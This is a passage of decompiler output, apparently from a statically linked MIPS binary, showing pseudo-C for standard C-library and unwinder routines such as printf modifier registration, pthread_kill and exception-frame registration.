      *(int *)(iVar1 + -0x7474) = iVar1 + -0x7474;
      syscall(0);
    }
    return uVar2;
  }
  iVar1 = getHWRegister(in_HW_ULR);
  *(uint *)(PTR_004a58b8 + iVar1) = -uVar2;
  return 0xffffffff;
}

// ---- expand_dynamic_string_token @ 00433338 ----

void expand_dynamic_string_token(int param_1,undefined4 param_2)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  
  iVar2 = _dl_dst_count(param_2);
  puVar1 = PTR_strlen_004a4c58;
  if (iVar2 == 0) {
    (*(code *)PTR_strdup_004a53bc)(param_2);
    return;
  }
  iVar3 = (*(code *)PTR_strlen_004a4c58)(param_2);
  if (*(int *)(param_1 + 0x29c) == 0) {
    if (**(char **)(param_1 + 4) != '\0') {
      __libc_assert_fail(PTR_LAB_004a4c50 + 0x7984,PTR_LAB_004a4c50 + 0x75f4,0x187,
                         PTR_LAB_004a4c50 + 0x7efc);
    }
    iVar5 = _dl_get_origin();
    *(int *)(param_1 + 0x29c) = iVar5;
    if (0xfffffffd < iVar5 - 1U) {
      uVar4 = 0;
      goto LAB_004333e8;
    }
  }
  else {
    uVar4 = 0;
    if (*(int *)(param_1 + 0x29c) == -1) goto LAB_004333e8;
  }
  uVar4 = (*(code *)puVar1)();
LAB_004333e8:
  uVar6 = *(uint *)PTR__dl_platformlen_004a5190;
  if (uVar6 < 0x12) {
    uVar6 = 0x12;
  }
  if (uVar6 < uVar4) {
    uVar6 = uVar4;
  }
  iVar2 = (*(code *)PTR_malloc_004a4c54)((uVar6 - 4) * iVar2 + iVar3 + 1);
  if (iVar2 != 0) {
    _dl_dst_substitute(param_1,param_2,iVar2);
    return;
  }
  return;
}

// ---- register_printf_modifier @ 004525e0 ----

undefined4 register_printf_modifier(uint *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  uint uVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 uVar6;
  uint *puVar7;
  undefined4 in_HW_ULR;
  
  puVar1 = PTR_004a4c14;
  uVar3 = *param_1;
  puVar7 = param_1;
  if (uVar3 == 0) {
LAB_0045263c:
    uVar6 = 0x16;
LAB_00452640:
    iVar5 = getHWRegister(in_HW_ULR);
    *(undefined4 *)(PTR_004a58b8 + iVar5) = uVar6;
    return 0xffffffff;
  }
  do {
    puVar7 = puVar7 + 1;
    if (0xff < uVar3) goto LAB_0045263c;
    uVar3 = *puVar7;
  } while (uVar3 != 0);
  uVar6 = 0x1c;
  if (*(int *)(PTR_004a4c14 + -0x778c) - 0x10U < 8) goto LAB_00452640;
  if (*(int *)(PTR_004a4c14 + -0x7788) == 0) {
    *(undefined4 *)(PTR_004a4c14 + -0x7788) = 1;
    SYNC(0);
  }
  else {
    (*(code *)PTR___lll_lock_wait_private_004a4c18)(PTR_004a4c14 + -0x7788);
  }
  puVar2 = PTR___printf_modifier_table_004a5250;
  if (*(int *)PTR___printf_modifier_table_004a5250 == 0) {
    iVar5 = (*(code *)PTR_calloc_004a4d5c)(0xff,4);
    *(int *)puVar2 = iVar5;
    if (iVar5 != 0) goto LAB_004526cc;
  }
  else {
LAB_004526cc:
    puVar4 = (undefined4 *)(*(code *)PTR_malloc_004a4c54)(((int)puVar7 - (int)param_1) + 8);
    if (puVar4 != (undefined4 *)0x0) {
      uVar3 = *(uint *)(puVar1 + -0x778c);
      uVar6 = *(undefined4 *)(*(int *)puVar2 + (uint)(byte)*param_1 * 4);
      *(uint *)(puVar1 + -0x778c) = uVar3 + 1;
      puVar4[1] = 1 << (uVar3 & 0x1f);
      *puVar4 = uVar6;
      wmemcpy((wchar_t *)(puVar4 + 2),(wchar_t *)(param_1 + 1),(int)puVar7 - (int)param_1 >> 2);
      uVar6 = puVar4[1];
      *(undefined4 **)(*(int *)puVar2 + (uint)(byte)*param_1 * 4) = puVar4;
      goto LAB_00452748;
    }
  }
  uVar6 = 0xffffffff;
LAB_00452748:
  SYNC(0);
  iVar5 = *(int *)(puVar1 + -0x7788);
  *(undefined4 *)(puVar1 + -0x7788) = 0;
  if (iVar5 < 2) {
    return uVar6;
  }
  (*(code *)PTR___lll_lock_wake_private_004a4c20)(puVar1 + -0x7788);
  return uVar6;
}

// ---- __handle_registered_modifier_mb @ 004527b4 ----

undefined4 __handle_registered_modifier_mb(undefined4 *param_1,int param_2)

{
  uint *puVar1;
  byte *pbVar2;
  uint *puVar3;
  int iVar4;
  uint uVar5;
  int *piVar6;
  byte *pbVar7;
  byte *pbVar8;
  int iVar9;
  int iVar10;
  byte *pbVar11;
  byte *pbVar12;
  
  pbVar8 = (byte *)*param_1;
  piVar6 = *(int **)(*(int *)PTR___printf_modifier_table_004a5250 + (uint)*pbVar8 * 4);
  if (piVar6 == (int *)0x0) {
    return 1;
  }
  pbVar7 = pbVar8 + 1;
  pbVar11 = (byte *)0x0;
  iVar9 = 0;
  iVar10 = 0;
  do {
    pbVar12 = pbVar11;
    if (pbVar8[1] == 0) {
      while (piVar6[2] != 0) {
        piVar6 = (int *)*piVar6;
        if (piVar6 == (int *)0x0) goto LAB_004528a0;
      }
      iVar4 = (int)pbVar7 - (int)pbVar8;
      pbVar2 = pbVar7;
    }
    else {
LAB_00452804:
      pbVar11 = pbVar7;
      puVar1 = (uint *)(piVar6 + 2);
      uVar5 = (uint)pbVar8[1];
      do {
        puVar3 = puVar1;
        if (*puVar3 == 0) {
          if ((int)pbVar11 - (int)pbVar8 <= iVar9) goto LAB_0045285c;
          iVar10 = piVar6[1];
          piVar6 = (int *)*piVar6;
          pbVar12 = pbVar11;
          iVar9 = (int)pbVar11 - (int)pbVar8;
          if (piVar6 != (int *)0x0) goto LAB_00452804;
          goto LAB_004528a0;
        }
        pbVar11 = pbVar11 + 1;
        if (uVar5 != *puVar3) goto LAB_0045285c;
        uVar5 = (uint)*pbVar11;
        puVar1 = puVar3 + 1;
      } while (uVar5 != 0);
      iVar4 = (int)pbVar11 - (int)pbVar8;
      pbVar2 = pbVar11;
      pbVar11 = pbVar12;
      if (puVar3[1] != 0) {
LAB_0045285c:
        piVar6 = (int *)*piVar6;
        pbVar11 = pbVar12;
        if (piVar6 == (int *)0x0) break;
        goto LAB_00452804;
      }
    }
    if (iVar9 < iVar4) {
      iVar10 = piVar6[1];
      iVar9 = iVar4;
      pbVar11 = pbVar2;
    }
    piVar6 = (int *)*piVar6;
  } while (piVar6 != (int *)0x0);
LAB_004528a0:
  if (iVar10 != 0) {
    *(ushort *)(param_2 + 0xe) = (ushort)iVar10 | *(ushort *)(param_2 + 0xe);
    *param_1 = pbVar11;
    return 0;
  }
  return 1;
}

// ---- __handle_registered_modifier_wc @ 004528f8 ----

undefined4 __handle_registered_modifier_wc(int *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  int *piVar5;
  int *piVar6;
  int *piVar7;
  int iVar8;
  int iVar9;
  int *piVar10;
  
  piVar7 = (int *)*param_1;
  piVar5 = *(int **)(*(int *)PTR___printf_modifier_table_004a5250 + *piVar7 * 4);
  if (piVar5 == (int *)0x0) {
    return 1;
  }
  piVar6 = piVar7 + 1;
  piVar10 = (int *)0x0;
  iVar8 = 0;
  iVar9 = 0;
  while (piVar7[1] == 0) {
    while (piVar5[2] != 0) {
      piVar5 = (int *)*piVar5;
      if (piVar5 == (int *)0x0) goto LAB_004529a0;
    }
    iVar4 = (int)piVar6 - (int)piVar7;
    piVar2 = piVar6;
LAB_004529d0:
    if (iVar8 < iVar4 >> 2) {
      iVar9 = piVar5[1];
      iVar8 = iVar4 >> 2;
      piVar10 = piVar2;
    }
LAB_00452994:
    piVar5 = (int *)*piVar5;
    if (piVar5 == (int *)0x0) goto LAB_004529a0;
  }
  do {
    piVar2 = piVar6;
    piVar1 = piVar5 + 2;
    iVar4 = piVar7[1];
    do {
      piVar3 = piVar1;
      if (*piVar3 == 0) {
        iVar4 = (int)piVar2 - (int)piVar7 >> 2;
        if (iVar4 <= iVar8) goto LAB_004529b0;
        iVar9 = piVar5[1];
        iVar8 = iVar4;
        piVar10 = piVar2;
        goto LAB_00452994;
      }
      piVar2 = piVar2 + 1;
      if (*piVar3 != iVar4) goto LAB_004529b0;
      iVar4 = *piVar2;
      piVar1 = piVar3 + 1;
    } while (iVar4 != 0);
    iVar4 = (int)piVar2 - (int)piVar7;
    if (piVar3[1] == 0) goto LAB_004529d0;
LAB_004529b0:
    piVar5 = (int *)*piVar5;
  } while (piVar5 != (int *)0x0);
LAB_004529a0:
  if (iVar9 != 0) {
    *(ushort *)(param_2 + 0xe) = (ushort)iVar9 | *(ushort *)(param_2 + 0xe);
    *param_1 = (int)piVar10;
    return 0;
  }
  return 1;
}

// ---- _IO_switch_to_main_wget_area @ 00453c60 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  
  puVar1 = (undefined4 *)param_1[0x17];
  uVar2 = puVar1[8];
  uVar4 = puVar1[1];
  uVar5 = puVar1[10];
  uVar3 = puVar1[2];
  *param_1 = *param_1 & 0xfffffeff;
  puVar1[1] = uVar5;
  puVar1[10] = uVar4;
  puVar1[2] = uVar2;
  puVar1[8] = uVar3;
  *puVar1 = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 004544fc ----

undefined4 _IO_switch_to_wget_mode(uint *param_1)

{
  int iVar1;
  uint uVar2;
  uint *puVar3;
  uint uVar4;
  
  puVar3 = (uint *)param_1[0x17];
  uVar4 = puVar3[4];
  if (puVar3[3] < uVar4) {
    iVar1 = (**(code **)(puVar3[0x22] + 0xc))(param_1,0xffffffff);
    if (iVar1 == -1) {
      return 0xffffffff;
    }
    puVar3 = (uint *)param_1[0x17];
    uVar4 = puVar3[4];
  }
  uVar2 = *param_1;
  if ((uVar2 & 0x100) == 0) {
    puVar3[2] = puVar3[6];
    if (puVar3[1] < uVar4) {
      puVar3[1] = uVar4;
    }
  }
  else {
    puVar3[2] = puVar3[9];
  }
  *puVar3 = uVar4;
  puVar3[5] = uVar4;
  puVar3[3] = uVar4;
  *param_1 = uVar2 & 0xfffff7ff;
  return 0;
}

// ---- __pthread_kill_implementation.constprop.0 @ 00457a20 ----
undefined4
__pthread_kill_implementation_constprop_0
          (int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined1 *puVar4;
  int *piVar5;
  undefined4 in_HW_ULR;
  undefined1 auStack_2c [16];
  int local_1c;
  
  puVar1 = PTR___stack_chk_guard_004a4c10;
  local_1c = *(int *)PTR___stack_chk_guard_004a4c10;
  iVar2 = getHWRegister(in_HW_ULR);
  if (param_1 == iVar2 + -0x74e0) {
    syscall(0);
    puVar4 = (undefined1 *)0x107e;
    if (param_4 != 0) {
      puVar4 = (undefined1 *)0xffffef82;
    }
    uVar3 = (*(code *)PTR_getpid_004a4e00)();
    syscall(0);
  }
  else {
    puVar4 = auStack_2c;
    syscall(0);
    piVar5 = (int *)(param_1 + 0x48c);
    if (*piVar5 == 0) {
      *piVar5 = 1;
      SYNC(0);
    }
    else {
      (*(code *)PTR___lll_lock_wait_private_004a4c18)
                (piVar5,PTR_BYTE_ARRAY_0048fff5_11__004a4c40 + -0x3d00,puVar4);
    }
    if (*(char *)(param_1 + 0x489) == '\0') {
      (*(code *)PTR_getpid_004a4e00)();
      syscall(0);
    }
    SYNC(0);
    iVar2 = *piVar5;
    *piVar5 = 0;
    if (1 < iVar2) {
      (*(code *)PTR___lll_lock_wake_private_004a4c20)(piVar5);
    }
    uVar3 = 3;
    param_2 = 0;
    syscall(0);
  }
  if (local_1c != *(int *)puVar1) {
    (*(code *)PTR___stack_chk_fail_004a4edc)(uVar3,puVar4,param_2);
    uVar3 = __pthread_kill_implementation_constprop_0();
    return uVar3;
  }
  return 0;
}

// ---- __pthread_kill_internal @ 00457c00 ----

void __pthread_kill_internal(void)

{
  __pthread_kill_implementation_constprop_0();
  return;
}

// ---- pthread_kill @ 00457c1c ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- btree_handle_root_split.part.0 @ 0046e874 ----

void btree_handle_root_split_part_0(undefined4 param_1,int *param_2,int *param_3)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined4 uVar6;
  int iVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  
  iVar2 = btree_allocate_node(param_1,*(int *)(*param_2 + 8) == 0);
  iVar7 = *param_2;
  *(undefined4 *)(iVar2 + 4) = *(undefined4 *)(iVar7 + 4);
  puVar4 = (undefined4 *)(iVar7 + 0xc);
  puVar1 = (undefined4 *)(iVar2 + 0xc);
  do {
    puVar5 = puVar1;
    puVar3 = puVar4;
    puVar4 = puVar3 + 4;
    uVar9 = puVar3[1];
    uVar8 = puVar3[2];
    uVar6 = puVar3[3];
    *puVar5 = *puVar3;
    puVar5[1] = uVar9;
    puVar5[2] = uVar8;
    puVar5[3] = uVar6;
    puVar1 = puVar5 + 4;
  } while (puVar4 != (undefined4 *)(iVar7 + 0x7c));
  uVar6 = puVar3[5];
  puVar5[4] = *puVar4;
  puVar5[5] = uVar6;
  *(int *)(iVar7 + 0x10) = iVar2;
  *(undefined4 *)(iVar7 + 0xc) = 0xffffffff;
  *(undefined4 *)(iVar7 + 8) = 0;
  *(undefined4 *)(iVar7 + 4) = 1;
  *param_3 = iVar7;
  *param_2 = iVar2;
  return;
}

// ---- __deregister_frame_info_bases.part.0 @ 0046fe10 ----

int __deregister_frame_info_bases_part_0(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int local_18;
  int local_14;
  
  iVar1 = btree_remove(PTR_004a4c14 + -0x7584,param_1);
  if (iVar1 == 0) {
    if (PTR_004a4c14[-0x7588] == '\0') {
      iVar1 = (*(code *)PTR_abort_004a4c44)();
      return iVar1;
    }
  }
  else {
    get_pc_range(iVar1,&local_18);
    if (local_18 == local_14) {
      iVar2 = *(int *)(iVar1 + 0x10);
    }
    else {
      btree_remove(PTR_004a4c14 + -0x7578);
      iVar2 = *(int *)(iVar1 + 0x10);
    }
    if (iVar2 < 0) {
      (*(code *)PTR_free_004a4c5c)(*(undefined4 *)(iVar1 + 0xc));
      return iVar1;
    }
  }
  return iVar1;
}

// ---- __register_frame_info_bases @ 004708c8 ----

void __register_frame_info_bases
               (int *param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    *param_2 = 0xffffffff;
    param_2[1] = param_3;
    puVar1 = PTR_004a4c14;
    param_2[2] = param_4;
    param_2[3] = param_1;
    param_2[4] = 0x1fe00000;
    btree_insert_isra_0(puVar1 + -0x7584,param_1,1,param_2);
    get_pc_range(param_2,&local_18);
    btree_insert_isra_0(PTR_004a4c14 + -0x7578,local_18,local_14 - local_18,param_2);
    return;
  }
  return;
}

// ---- __register_frame_info @ 0047099c ----

void __register_frame_info(int *param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    puVar1 = PTR_004a4c14 + -0x7584;
    *param_2 = 0xffffffff;
    param_2[3] = param_1;
    param_2[4] = 0x1fe00000;
    param_2[1] = 0;
    param_2[2] = 0;
    btree_insert_isra_0(puVar1,param_1,1,param_2);
    get_pc_range(param_2,&local_18);
    btree_insert_isra_0(PTR_004a4c14 + -0x7578,local_18,local_14 - local_18,param_2);
    return;
  }
  return;
}

// ---- __register_frame @ 00470a68 ----

void __register_frame(int *param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int local_18;
  int local_14;
  
  if (*param_1 == 0) {
    return;
  }
  puVar2 = (undefined4 *)(*(code *)PTR_malloc_004a4c54)(0x18);
  puVar2[3] = param_1;
  *puVar2 = 0xffffffff;
  puVar1 = PTR_004a4c14;
  puVar2[4] = 0x1fe00000;
  puVar2[1] = 0;
  puVar2[2] = 0;
  btree_insert_isra_0(puVar1 + -0x7584,param_1,1,puVar2);
  get_pc_range(puVar2,&local_18);
  btree_insert_isra_0(PTR_004a4c14 + -0x7578,local_18,local_14 - local_18,puVar2);
  return;
}

// ---- __register_frame_info_table_bases @ 00470b48 ----

void __register_frame_info_table_bases
               (undefined4 param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  param_2[1] = param_3;
  puVar1 = PTR_004a4c14;
  param_2[2] = param_4;
  param_2[4] = 0x5fe00000;
  btree_insert_isra_0(puVar1 + -0x7584,param_1,1,param_2);
  get_pc_range(param_2,&local_18);
  btree_insert_isra_0(PTR_004a4c14 + -0x7578,local_18,local_14 - local_18,param_2);
  return;
}

// ---- __register_frame_info_table @ 00470bf8 ----

void __register_frame_info_table(undefined4 param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int local_18;
  int local_14;
  
  param_2[1] = 0;
  param_2[2] = 0;
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  puVar1 = PTR_004a4c14;
  param_2[4] = 0x5fe00000;
  btree_insert_isra_0(puVar1 + -0x7584,param_1,1,param_2);
  get_pc_range(param_2,&local_18);
  btree_insert_isra_0(PTR_004a4c14 + -0x7578,local_18,local_14 - local_18,param_2);
  return;
}

// ---- __register_frame_table @ 00470ca8 ----

void __register_frame_table(undefined4 param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int local_18;
  int local_14;
  
  puVar2 = (undefined4 *)(*(code *)PTR_malloc_004a4c54)(0x18);
  puVar2[3] = param_1;
  *puVar2 = 0xffffffff;
  puVar1 = PTR_004a4c14;
  puVar2[4] = 0x5fe00000;
  puVar2[1] = 0;
  puVar2[2] = 0;
  btree_insert_isra_0(puVar1 + -0x7584,param_1,1,puVar2);
  get_pc_range(puVar2,&local_18);
  btree_insert_isra_0(PTR_004a4c14 + -0x7578,local_18,local_14 - local_18,puVar2);
  return;
}

// ---- __deregister_frame_info_bases @ 00470d74 ----

undefined4 __deregister_frame_info_bases(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame_info @ 00470dac ----

undefined4 __deregister_frame_info(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame @ 00470de4 ----

void __deregister_frame(int *param_1)

{
  undefined4 uVar1;
  
  if (*param_1 == 0) {
    return;
  }
  uVar1 = __deregister_frame_info_bases_part_0();
  (*(code *)PTR_free_004a4c5c)(uVar1);
  return;
}
